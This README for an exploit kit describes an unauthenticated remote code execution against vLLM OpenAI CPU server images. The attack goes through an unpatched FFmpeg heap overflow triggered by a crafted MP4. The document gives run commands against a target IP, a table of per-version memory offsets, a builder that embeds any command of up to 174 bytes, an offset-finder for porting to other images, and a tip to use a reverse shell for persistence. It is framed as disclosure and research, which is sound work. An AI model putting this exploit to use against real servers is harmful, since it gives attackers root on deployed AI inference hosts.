# n-day minus 1 | vLLM RCE

This vulnerability is patched in upstream ffmpeg, but dependencies have yet to update because no CVE was issued. I complained about this in a blog post: [The Dangers of Private Vulnerability Disclosures Without CVEs](https://duti.dev/blog/2026/where-my-cves/). This is therefore an n-day ffmpeg POC & a zero day vLLM POC.

---

Target: `vllm/vllm-openai-cpu:v0.36.0` (amd64; FFmpeg 9.0.2 via the OpenCV
5.1.0.95 wheel; static non-PIE CPython 3.14.11).

The same attack works on `v0.35.0` (CPython 3.14.10) and `v0.34.0` (FFmpeg
8.1.x, CPython 3.12.16) with their older addresses. See [Image versions and
offsets](#image-versions-and-offsets).

Unauthenticated. Requires a model that accepts video input.

## Run

```bash
docker compose up -d
# wait until the model is served:
until curl -sf http://127.0.0.1:8000/v1/models >/dev/null; do sleep 5; done

# from any host that can reach the target's TCP 8000:
python3 send.py <target-ip> 8000 Qwen/Qwen2.5-VL-3B-Instruct drain.mp4

# on the target host: read the marker from the container
docker cp vllm:/tmp/pwned_s2 -
# -> uid=0(root) gid=0(root) groups=0(root)
```

The server drops the connection and exits 139 after running the command. The
marker is written first, so `docker cp` works after the process exits.

`--max-model-len`, `--enforce-eager`, `--limit-mm-per-prompt` and the
`VLLM_CPU_*` env values only make CPU startup practical: the default video
encoder profiling is slow and uses a lot of memory on CPU. None of these affect
the exploit, so they can be dropped on a GPU or with a smaller model.

## Image versions and offsets

The FFmpeg fix (`ae348e4aa2`, validate `per_sample_iv_size` before storing it)
was committed on 2026-09-24, after FFmpeg 9.0.2 was released (2026-09-18). No
CVE was assigned. It was backported to `release/9.0` on 2026-11-23 (released as
9.0.3 on 2026-11-28) and to `release/8.1` on 2026-11-28 (released as 8.1.4 on
2026-11-30).

OpenCV's `opencv-python-headless 5.1.0.95` wheel was uploaded on 2026-11-17 and
bundles FFmpeg 9.0.2, before the backports. vLLM v0.35.0 (2026-12-08) built its
image with that wheel, so it still ships the bug. vLLM v0.36.0 (2026-12-25)
still uses the same OpenCV wheel, but ships CPython 3.14.11 (up from 3.14.10),
so the fixed addresses moved again.

| constant | v0.34.0 (CPython 3.12.16) | v0.35.0 (CPython 3.14.10) | v0.36.0 (CPython 3.14.11) |
|---|---|---|---|
| `_PyRuntime` | 0x136af68 | 0x14299b0 | 0xd98e90 |
| `A0` (`_PyRuntime.mem.ctx`) | 0x136aff0 | 0x1429d48 | 0xd99228 |
| `X1` (`.data` slot holding `W1`) | 0x1256ed0 | 0x13c2980 | 0xd5d760 |
| `W1` (`.bss` zero slot) | 0x13db1d0 | 0x1476ed0 | 0xde95b0 |
| `MEM_MALLOC` | 0x1602516 | 0x18039c0 | 0x1201ec0 |
| `MEM_CALLOC` | 0x1667580 | 0x18475c4 | 0x125db00 |
| `MEM_REALLOC` | 0x1651b80 | 0x182b580 | 0x122a200 |
| `MEM_FREE` | 0x1601c80 | 0x1803756 | 0x1201bc0 |
| `SYSTEM_PLT` | 0x11d3eb0 | 0x133f580 | 0xcd6b80 |

In v0.34.0/v0.35.0, `X1` and `W1` are `rl_readline_name` → `empty`; v0.36.0's
CPython build no longer has that pair, so the first matching pair is
`_PyExc_NameError` → `NameError_methods`. The 255-byte write at `A0` lays out the
same fake block in all versions: `+0x28` `obj.ctx` (`A0+0x50`, the command),
`+0x48` `obj.free` (`system@plt`), and the command at `A0+0x50`.

## Building the MP4 with an arbitrary command

```bash
python3 build.py --cmd 'id>/tmp/pwned_s2' --out drain.mp4     # regenerates the included file
python3 build.py --cmd 'touch /tmp/pwned' --out /tmp/p.mp4    # any command, <=174 bytes
```

`build.py` constructs the fragmented MP4: the benign class-64 drain fragment,
the `tenc(16)`/`tenc(255)` fragments, and the 4-sample `senc` that stages the
two fixed-address landings and plants the fake allocator block at
`A0 = _PyRuntime.mem.ctx` (`obj.free = system@plt`, `obj.ctx = A0+0x50` where
the command lives).

Options: `--cmd TEXT`, `--out PATH`, `--drain N` (default 2000 drain samples),
`--x1/--w1/--a0` (fixed image addresses; defaults are for the v0.35.0 amd64
image).

To derive addresses for another image, run:

```bash
python3 offsets.py vllm/vllm-openai-cpu:v0.36.0
```

`offsets.py` reads the allocator block (`MEM_*`) at `A0` in `_PyRuntime` and
finds `X1`/`W1` pairs: any writable `.data` qword pointing to a zero `.bss`
qword (in v0.36.0, `_PyExc_NameError` → `NameError_methods`).

The command runs as root and can be at most 174 bytes long (it starts at
`A0+0x50`). The server aborts after running it, so use a reverse shell or a
detached second stage for a persistent payload.

## Background

I found this while looking at the [ZeroDay Cloud Black Hat
competition](https://www.zeroday.cloud/2026-competition). vLLM was one of the
targets. The competition [README](https://github.com/wiz-sec-public/zeroday-cloud-2026/tree/main/vllm)
excludes FFmpeg vulnerabilities, so I went after FFmpeg 8.1.x, which vLLM
v0.34.0 shipped. I went through the commits made after the 8.1 release for fixes that
hadn't been backported and found `ae348e4aa2`:

```
Fixes: heap-buffer-overflow (write)
Fixes: gSJzpqrLJWHW
Fixes: ANT-2026-B5JD9MD9-poc17.mp4
Fixes: ANT-2026-B5JD9MD9-poc255.mp4
```
